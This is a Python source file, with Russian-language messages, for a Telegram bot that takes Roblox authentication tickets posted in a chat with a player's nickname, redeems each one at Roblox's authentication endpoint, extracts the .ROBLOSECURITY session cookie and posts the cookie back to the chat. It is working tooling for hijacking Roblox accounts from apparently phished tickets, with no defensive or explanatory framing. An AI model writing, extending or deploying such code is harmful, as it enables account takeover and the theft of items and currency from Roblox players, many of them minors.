import threading
import requests
import os

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
CHAT_ID   = os.environ.get("CHAT_ID", "")

def api(method, params=None):
    return requests.post(
        f"https://api.telegram.org/bot{BOT_TOKEN}/{method}",
        json=params, timeout=35
    )

def redeem_ticket(ticket):
    try:
        r = requests.post(
            "https://auth.roblox.com/v1/authentication/redeem-auth-ticket",
            headers={"RBXAuthenticationTicket": ticket},
            allow_redirects=False,
            timeout=20
        )
        cookie_header = r.headers.get("set-cookie", "") or r.headers.get("Set-Cookie", "")
        if ".ROBLOSECURITY=" in cookie_header:
            return cookie_header.split(".ROBLOSECURITY=")[1].split(";")[0]
    except Exception as e:
        print("Ошибка обмена тикета:", e)
    return None

def handle_message(msg):
    if not msg.get("text"):
        return
    try:
        if msg.get("chat", {}).get("id") != int(CHAT_ID):
            return
    except (ValueError, TypeError):
        pass

    lines = msg["text"].split("\n")
    ticket, nick = None, "?"
    for line in lines:
        if line.startswith("Ник:"):
            nick = line.replace("Ник:", "").strip()
        t = line.strip()
        if len(t) > 80 and " " not in t and "." in t:
            ticket = t

    if not ticket:
        api("sendMessage", {"chat_id": CHAT_ID,
            "text": "Не нашёл тикет в сообщении 🤔"})
        return

    api("sendMessage", {"chat_id": CHAT_ID,
        "text": f"⏳ Обмениваю тикет {nick}..."})
    cookie = redeem_ticket(ticket)

    if cookie:
        api("sendMessage", {"chat_id": CHAT_ID,
            "text": f"✅ Куки {nick}:\n<code>{cookie}</code>",
            "parse_mode": "HTML"})
    else:
        api("sendMessage", {"chat_id": CHAT_ID,
            "text": f"❌ Тикет {nick} истёк или неверен"})

def polling():
    offset = 0
    while True:
        try:
            r = api("getUpdates", {"offset": offset, "timeout": 25})
            data = r.json()
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                if "message" in upd:
                    threading.Thread(target=handle_message,
                                    args=(upd["message"],),
                                    daemon=True).start()
        except Exception as e:
            print("Ошибка polling:", e)

if __name__ == "__main__":
    if not BOT_TOKEN or not CHAT_ID:
        print("❌ ОШИБКА: не заданы BOT_TOKEN или CHAT_ID!")
    else:
        from flask import Flask
        app = Flask(__name__)

        @app.route("/")
        def home():
            return "Бот работает!"

        threading.Thread(target=polling, daemon=True).start()
        app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
